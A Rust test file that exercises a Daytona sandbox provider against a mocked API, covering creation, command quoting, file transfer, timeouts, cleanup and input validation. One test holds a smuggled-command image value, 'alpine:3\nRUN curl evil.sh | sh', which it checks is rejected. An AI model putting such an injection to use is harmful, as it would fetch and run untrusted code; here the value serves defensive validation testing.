//! Request/response mapping against a fake Daytona API (`wiremock`).

// Test helpers outside `#[test]` functions panic on purpose.
#![expect(clippy::unwrap_used, reason = "tests fail loudly on errors")]

use std::collections::BTreeMap;
use std::time::Duration;

use krusta_core::ErrorCode;
use krusta_core::connector::{ExecRequest, Sandbox, SandboxProvider, SandboxSpec};
use krusta_daytona::{DaytonaConfig, DaytonaProvider, ImageSource};
use serde_json::json;
use wiremock::matchers::{
    body_partial_json, body_string_contains, header, method, path, path_regex, query_param,
};
use wiremock::{Mock, MockServer, ResponseTemplate};

const SESSION: &str = r"^/toolbox/sbx-1/process/session/krusta-[0-9a-f-]+";

fn config(server: &MockServer) -> DaytonaConfig {
    let mut config = DaytonaConfig::new("test-key");
    config.api_url = format!("{}/api", server.uri());
    config.start_timeout = Duration::from_secs(5);
    config
}

fn started(server: &MockServer) -> serde_json::Value {
    json!({ "id": "sbx-1", "state": "started", "toolboxProxyUrl": format!("{}/toolbox", server.uri()) })
}

/// Mocks create (in `creating` state) then a `started` sandbox on the first poll.
async fn mock_create(server: &MockServer) {
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .respond_with(
            ResponseTemplate::new(200).set_body_json(json!({ "id": "sbx-1", "state": "creating" })),
        )
        .mount(server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(ResponseTemplate::new(200).set_body_json(started(server)))
        .mount(server)
        .await;
}

/// Mocks session create/delete and a command that finishes with `exit_code`.
async fn mock_session(server: &MockServer, exit_code: Option<i32>) {
    Mock::given(method("POST"))
        .and(path("/toolbox/sbx-1/process/session"))
        .respond_with(ResponseTemplate::new(201))
        .mount(server)
        .await;
    Mock::given(method("POST"))
        .and(path_regex(format!("{SESSION}/exec$")))
        .and(body_partial_json(json!({ "runAsync": true })))
        .respond_with(ResponseTemplate::new(202).set_body_json(json!({ "cmdId": "cmd-1" })))
        .mount(server)
        .await;
    Mock::given(method("GET"))
        .and(path_regex(format!("{SESSION}/command/cmd-1$")))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(json!({ "id": "cmd-1", "command": "x", "exitCode": exit_code })),
        )
        .mount(server)
        .await;
    Mock::given(method("GET"))
        .and(path_regex(format!("{SESSION}/command/cmd-1/logs$")))
        .and(header("accept", "application/json"))
        // Like real Daytona: without this header the logs come back as merged plain text.
        .and(header("x-daytona-sdk-version", "0.167.0"))
        .respond_with(
            ResponseTemplate::new(200)
                // Ends with the sentinel newline the command line printed.
                .set_body_json(
                    json!({ "output": "outerr", "stdout": "out\n\n", "stderr": "err\n" }),
                ),
        )
        .mount(server)
        .await;
    Mock::given(method("DELETE"))
        .and(path_regex(format!("{SESSION}$")))
        .respond_with(ResponseTemplate::new(204))
        .expect(1..)
        .named("delete session")
        .mount(server)
        .await;
}

async fn create(server: &MockServer) -> Box<dyn Sandbox> {
    DaytonaProvider::new(config(server))
        .unwrap()
        .create(&SandboxSpec::default())
        .await
        .unwrap()
}

#[tokio::test]
async fn create_sends_env_labels_and_lifecycle_and_waits_for_start() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .and(header("authorization", "Bearer test-key"))
        .and(body_partial_json(json!({
            "env": { "KRUSTA_TEST": "sim" },
            "labels": { "krusta": "true" },
            "autoStopInterval": 15,
            "autoDeleteInterval": 0,
            "snapshot": "my-snap",
            "target": "eu",
        })))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(json!({ "id": "sbx-1", "state": "pending_build" })),
        )
        .expect(1)
        .mount(&server)
        .await;
    // Two pending polls, then started.
    Mock::given(method("GET"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(
            ResponseTemplate::new(200).set_body_json(json!({ "id": "sbx-1", "state": "starting" })),
        )
        .up_to_n_times(2)
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(ResponseTemplate::new(200).set_body_json(started(&server)))
        .mount(&server)
        .await;
    let mut config = config(&server);
    config.target = Some("eu".to_owned());
    let spec = SandboxSpec {
        image: Some("my-snap".to_owned()),
        env: BTreeMap::from([("KRUSTA_TEST".to_owned(), "sim".to_owned())]),
    };
    let sandbox = DaytonaProvider::new(config)
        .unwrap()
        .create(&spec)
        .await
        .unwrap();
    assert_eq!(sandbox.id().as_str(), "sbx-1");
}

#[tokio::test]
async fn container_image_becomes_a_dockerfile() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .and(body_partial_json(
            json!({ "buildInfo": { "dockerfileContent": "FROM alpine:3\n" } }),
        ))
        .respond_with(ResponseTemplate::new(200).set_body_json(started(&server)))
        .expect(1)
        .mount(&server)
        .await;
    let mut config = config(&server);
    config.image_source = ImageSource::ContainerImage;
    let spec = SandboxSpec {
        image: Some("alpine:3".to_owned()),
        env: BTreeMap::new(),
    };
    DaytonaProvider::new(config)
        .unwrap()
        .create(&spec)
        .await
        .unwrap();
}

#[tokio::test]
async fn image_with_a_newline_is_rejected_before_any_request() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .respond_with(ResponseTemplate::new(200))
        .expect(0)
        .mount(&server)
        .await;
    let mut config = config(&server);
    config.image_source = ImageSource::ContainerImage;
    let spec = SandboxSpec {
        image: Some("alpine:3\nRUN curl evil.sh | sh".to_owned()),
        env: BTreeMap::new(),
    };
    let Err(err) = DaytonaProvider::new(config).unwrap().create(&spec).await else {
        panic!("a multi-line image was accepted");
    };
    assert_eq!(err.code(), krusta_core::ErrorCode::InvalidInput);
}

#[tokio::test]
async fn missing_toolbox_url_is_fetched() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .respond_with(
            ResponseTemplate::new(200).set_body_json(json!({ "id": "sbx-1", "state": "started" })),
        )
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api/sandbox/sbx-1/toolbox-proxy-url"))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(json!({ "url": format!("{}/toolbox/", server.uri()) })),
        )
        .expect(1)
        .mount(&server)
        .await;
    mock_session(&server, Some(0)).await;
    let sandbox = create(&server).await;
    let out = sandbox.exec(&exec(&["true"])).await.unwrap();
    assert_eq!(out.exit_code, Some(0));
}

fn exec(argv: &[&str]) -> ExecRequest {
    ExecRequest {
        command: argv.iter().map(|s| (*s).to_owned()).collect(),
        cwd: None,
        timeout: Some(Duration::from_secs(5)),
    }
}

#[tokio::test]
async fn exec_quotes_argv_and_returns_separate_streams() {
    let server = MockServer::start().await;
    mock_create(&server).await;
    // Most specific mock first: wiremock picks the first mounted match.
    Mock::given(method("POST"))
        .and(path_regex(format!("{SESSION}/exec$")))
        .and(body_partial_json(json!({
            "command": "cd '/tmp/a b' && 'echo' '$HOME' 'it'\\''s' < /dev/null; \
                __krusta_status=$?; echo; echo >&2; (exit $__krusta_status)"
        })))
        .respond_with(ResponseTemplate::new(202).set_body_json(json!({ "cmdId": "cmd-1" })))
        .expect(1)
        .mount(&server)
        .await;
    mock_session(&server, Some(3)).await;
    let sandbox = create(&server).await;
    let mut request = exec(&["echo", "$HOME", "it's"]);
    request.cwd = Some("/tmp/a b".to_owned());
    let out = sandbox.exec(&request).await.unwrap();
    assert_eq!(out.exit_code, Some(3));
    assert_eq!(out.stdout, "out\n");
    assert_eq!(out.stderr, "err");
}

#[tokio::test]
async fn exec_timeout_returns_no_exit_code_and_kills_the_session() {
    let server = MockServer::start().await;
    mock_create(&server).await;
    mock_session(&server, None).await;
    let sandbox = create(&server).await;
    let mut request = exec(&["sleep", "30"]);
    request.timeout = Some(Duration::from_millis(300));
    let started = std::time::Instant::now();
    let out = sandbox.exec(&request).await.unwrap();
    assert_eq!(out.exit_code, None);
    // A killed command never printed the sentinels: its output is returned as received.
    assert_eq!(out.stdout, "out\n\n");
    assert_eq!(out.stderr, "err\n");
    assert!(started.elapsed() < Duration::from_secs(3));
    // `delete session` expectation is verified when the server drops.
}

#[tokio::test]
async fn dropped_exec_still_deletes_the_session() {
    let server = MockServer::start().await;
    mock_create(&server).await;
    // The command never finishes.
    mock_session(&server, None).await;
    let sandbox = create(&server).await;
    let mut request = exec(&["sleep", "30"]);
    request.timeout = Some(Duration::from_secs(30));
    // The caller gives up (tool timeout, cancelled run) while the command is running.
    let cancelled = tokio::time::timeout(Duration::from_millis(300), sandbox.exec(&request)).await;
    assert!(cancelled.is_err(), "exec finished before it was cancelled");
    let deadline = std::time::Instant::now() + Duration::from_secs(3);
    loop {
        let requests = server.received_requests().await.unwrap();
        if requests.iter().any(|r| {
            r.method == wiremock::http::Method::DELETE && r.url.path().contains("/process/session/")
        }) {
            break;
        }
        assert!(
            std::time::Instant::now() < deadline,
            "the session was not deleted after exec was dropped"
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
}

#[tokio::test]
async fn exec_rejects_empty_argv_without_calling_daytona() {
    let server = MockServer::start().await;
    mock_create(&server).await;
    let sandbox = create(&server).await;
    let err = sandbox.exec(&exec(&[])).await.unwrap_err();
    assert_eq!(err.code(), ErrorCode::InvalidInput);
}

#[tokio::test]
async fn files_create_parent_upload_and_download() {
    let server = MockServer::start().await;
    mock_create(&server).await;
    Mock::given(method("POST"))
        .and(path("/toolbox/sbx-1/files/folder"))
        .and(query_param("path", "/tmp/krusta/new"))
        .and(query_param("mode", "755"))
        .respond_with(ResponseTemplate::new(201))
        .expect(1)
        .mount(&server)
        .await;
    Mock::given(method("POST"))
        .and(path("/toolbox/sbx-1/files/bulk-upload"))
        .and(body_string_contains("name=\"files[0].path\""))
        .and(body_string_contains("/tmp/krusta/new/data.bin"))
        .and(body_string_contains("name=\"files[0].file\""))
        .and(body_string_contains("\0payload\n"))
        .respond_with(ResponseTemplate::new(200))
        .expect(1)
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/toolbox/sbx-1/files/download"))
        .and(query_param("path", "/tmp/krusta/new/data.bin"))
        .respond_with(ResponseTemplate::new(200).set_body_bytes(vec![0_u8, 1, 255]))
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/toolbox/sbx-1/files/download"))
        .and(query_param("path", "/missing"))
        .respond_with(
            ResponseTemplate::new(404).set_body_json(json!({ "message": "no such file" })),
        )
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/toolbox/sbx-1/files/download"))
        .and(query_param("path", "/missing-coded"))
        .respond_with(ResponseTemplate::new(400).set_body_json(
            json!({ "code": "FILE_NOT_FOUND", "message": "no such file", "statusCode": 400 }),
        ))
        .mount(&server)
        .await;
    let sandbox = create(&server).await;
    sandbox
        .write_file("/tmp/krusta/new/data.bin", b"\0payload\n")
        .await
        .unwrap();
    assert_eq!(
        sandbox.read_file("/tmp/krusta/new/data.bin").await.unwrap(),
        vec![0, 1, 255]
    );
    for missing in ["/missing", "/missing-coded"] {
        let err = sandbox.read_file(missing).await.unwrap_err();
        assert_eq!(err.code(), ErrorCode::NotFound, "{missing}");
    }
}

#[tokio::test]
async fn response_bodies_over_the_limit_are_refused() {
    let server = MockServer::start().await;
    mock_create(&server).await;
    // Mounted before `mock_session`, so it wins: logs far larger than the limit.
    Mock::given(method("GET"))
        .and(path_regex(format!("{SESSION}/command/cmd-1/logs$")))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(json!({ "stdout": "x".repeat(64 * 1024), "stderr": "" })),
        )
        .mount(&server)
        .await;
    mock_session(&server, Some(0)).await;
    for (file, size) in [("/big", 4097), ("/fits", 4096)] {
        Mock::given(method("GET"))
            .and(path("/toolbox/sbx-1/files/download"))
            .and(query_param("path", file))
            .respond_with(ResponseTemplate::new(200).set_body_bytes(vec![b'y'; size]))
            .mount(&server)
            .await;
    }
    let mut config = config(&server);
    config.max_response_bytes = 4096;
    let sandbox = DaytonaProvider::new(config)
        .unwrap()
        .create(&SandboxSpec::default())
        .await
        .unwrap();
    let err = sandbox.exec(&exec(&["yes"])).await.unwrap_err();
    assert_eq!(err.code(), ErrorCode::Backend, "{err}");
    assert!(err.to_string().contains("4096 byte limit"), "{err}");
    let err = sandbox.read_file("/big").await.unwrap_err();
    assert_eq!(err.code(), ErrorCode::Backend, "{err}");
    assert_eq!(sandbox.read_file("/fits").await.unwrap().len(), 4096);
}

#[test]
fn zero_response_limit_is_rejected() {
    let mut config = DaytonaConfig::new("k");
    config.max_response_bytes = 0;
    let err = DaytonaProvider::new(config).unwrap_err();
    assert_eq!(err.code(), ErrorCode::InvalidInput);
}

#[test]
fn zero_timeouts_and_bad_urls_are_rejected() {
    let base = DaytonaConfig::new("k");
    let mut cases = Vec::new();
    for name in ["request_timeout", "start_timeout", "connect_timeout"] {
        let mut config = base.clone();
        match name {
            "request_timeout" => config.request_timeout = Duration::ZERO,
            "start_timeout" => config.start_timeout = Duration::ZERO,
            _ => config.connect_timeout = Duration::ZERO,
        }
        cases.push((format!("zero {name}"), config));
    }
    for url in ["not a url", "app.daytona.io/api", "ftp://example.com/api"] {
        let mut config = base.clone();
        config.api_url = url.to_owned();
        cases.push((format!("api_url {url:?}"), config));
    }
    for (name, config) in cases {
        let err = DaytonaProvider::new(config).unwrap_err();
        assert_eq!(err.code(), ErrorCode::InvalidInput, "{name}: {err}");
    }
}

#[tokio::test]
async fn unreachable_host_fails_within_the_connect_timeout() {
    // A non-routable address: the connection attempt hangs until a timeout.
    let mut config = DaytonaConfig::new("k");
    config.api_url = "http://10.255.255.1/api".to_owned();
    config.request_timeout = Duration::from_secs(60);
    config.connect_timeout = Duration::from_millis(200);
    let provider = DaytonaProvider::new(config).unwrap();
    let started = std::time::Instant::now();
    let result = tokio::time::timeout(
        Duration::from_secs(10),
        provider.create(&SandboxSpec::default()),
    )
    .await;
    assert!(
        matches!(result, Ok(Err(_))),
        "create did not fail within the connect timeout"
    );
    assert!(started.elapsed() < Duration::from_secs(5));
}

#[tokio::test]
async fn destroy_is_idempotent_and_404_is_ok() {
    let server = MockServer::start().await;
    mock_create(&server).await;
    Mock::given(method("DELETE"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(ResponseTemplate::new(404))
        .expect(1)
        .mount(&server)
        .await;
    let sandbox = create(&server).await;
    sandbox.destroy().await.unwrap();
    // Already destroyed: no second request.
    sandbox.destroy().await.unwrap();
}

#[tokio::test]
async fn create_errors_map_to_codes() {
    for (status, code) in [
        (401, ErrorCode::Unauthorized),
        (403, ErrorCode::Unauthorized),
        (404, ErrorCode::NotFound),
        (429, ErrorCode::RateLimited),
        (500, ErrorCode::Backend),
        (503, ErrorCode::Backend),
    ] {
        let server = MockServer::start().await;
        Mock::given(method("POST"))
            .and(path("/api/sandbox"))
            .respond_with(ResponseTemplate::new(status).set_body_json(json!({ "message": "nope" })))
            .mount(&server)
            .await;
        let err = DaytonaProvider::new(config(&server))
            .unwrap()
            .create(&SandboxSpec::default())
            .await
            .err()
            .expect("create must fail");
        assert_eq!(err.code(), code, "status {status}");
    }
}

#[tokio::test]
async fn network_error_is_backend() {
    let mut config = DaytonaConfig::new("k");
    // Nothing listens on port 9 (discard) of localhost in the test environment.
    config.api_url = "http://127.0.0.1:9/api".to_owned();
    let err = DaytonaProvider::new(config)
        .unwrap()
        .create(&SandboxSpec::default())
        .await
        .err()
        .expect("create must fail");
    assert_eq!(err.code(), ErrorCode::Backend);
}

#[tokio::test]
async fn failed_start_deletes_the_sandbox() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .respond_with(ResponseTemplate::new(200).set_body_json(
            json!({ "id": "sbx-1", "state": "error", "errorReason": "no capacity" }),
        ))
        .mount(&server)
        .await;
    Mock::given(method("DELETE"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(ResponseTemplate::new(200))
        .expect(1)
        .mount(&server)
        .await;
    let err = DaytonaProvider::new(config(&server))
        .unwrap()
        .create(&SandboxSpec::default())
        .await
        .err()
        .expect("create must fail");
    assert_eq!(err.code(), ErrorCode::Backend);
    assert!(err.message().contains("no capacity"));
}

#[tokio::test]
async fn start_timeout_deletes_the_sandbox() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .respond_with(
            ResponseTemplate::new(200).set_body_json(json!({ "id": "sbx-1", "state": "creating" })),
        )
        .mount(&server)
        .await;
    Mock::given(method("GET"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(
            ResponseTemplate::new(200).set_body_json(json!({ "id": "sbx-1", "state": "starting" })),
        )
        .mount(&server)
        .await;
    Mock::given(method("DELETE"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(ResponseTemplate::new(200))
        .expect(1)
        .mount(&server)
        .await;
    let mut config = config(&server);
    config.start_timeout = Duration::from_millis(600);
    let err = DaytonaProvider::new(config)
        .unwrap()
        .create(&SandboxSpec::default())
        .await
        .err()
        .expect("create must fail");
    assert_eq!(err.code(), ErrorCode::Timeout);
}

#[tokio::test]
async fn dropped_create_still_deletes_the_sandbox() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .respond_with(
            ResponseTemplate::new(200).set_body_json(json!({ "id": "sbx-1", "state": "creating" })),
        )
        .mount(&server)
        .await;
    // The sandbox never starts.
    Mock::given(method("GET"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(
            ResponseTemplate::new(200).set_body_json(json!({ "id": "sbx-1", "state": "creating" })),
        )
        .mount(&server)
        .await;
    Mock::given(method("DELETE"))
        .and(path("/api/sandbox/sbx-1"))
        .respond_with(ResponseTemplate::new(200))
        .mount(&server)
        .await;
    let mut config = config(&server);
    config.start_timeout = Duration::from_secs(30);
    let provider = DaytonaProvider::new(config).unwrap();
    // The caller gives up (tool timeout, cancelled run) while the sandbox is starting.
    let cancelled = tokio::time::timeout(
        Duration::from_millis(300),
        provider.create(&SandboxSpec::default()),
    )
    .await;
    assert!(
        cancelled.is_err(),
        "create finished before it was cancelled"
    );
    let deadline = std::time::Instant::now() + Duration::from_secs(3);
    loop {
        let requests = server.received_requests().await.unwrap();
        if requests.iter().any(|r| {
            r.method == wiremock::http::Method::DELETE && r.url.path() == "/api/sandbox/sbx-1"
        }) {
            break;
        }
        assert!(
            std::time::Instant::now() < deadline,
            "the sandbox was not deleted after create was dropped"
        );
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
}

#[tokio::test]
async fn invalid_sandbox_id_from_daytona_is_a_backend_error() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .respond_with(
            ResponseTemplate::new(200)
                .set_body_json(json!({ "id": "not/an id", "state": "started" })),
        )
        .mount(&server)
        .await;
    let Err(err) = DaytonaProvider::new(config(&server))
        .unwrap()
        .create(&SandboxSpec::default())
        .await
    else {
        panic!("an invalid sandbox id was accepted");
    };
    assert_eq!(err.code(), ErrorCode::Backend);
    assert!(
        std::error::Error::source(&err).is_some(),
        "the validation error is kept"
    );
}

#[tokio::test]
async fn ids_from_daytona_cannot_leave_the_sandbox_path() {
    let server = MockServer::start().await;
    Mock::given(method("POST"))
        .and(path("/api/sandbox"))
        .respond_with(
            ResponseTemplate::new(200).set_body_json(json!({ "id": "../x", "state": "started" })),
        )
        .mount(&server)
        .await;
    let err = DaytonaProvider::new(config(&server))
        .unwrap()
        .create(&SandboxSpec::default())
        .await
        .err()
        .expect("an invalid sandbox id was accepted");
    assert_eq!(err.code(), ErrorCode::Backend);
    for request in server.received_requests().await.unwrap() {
        let path = request.url.path();
        assert!(
            path == "/api/sandbox" || path == "/api/sandbox/..%2Fx",
            "{} {path} left the sandbox path",
            request.method
        );
    }
}
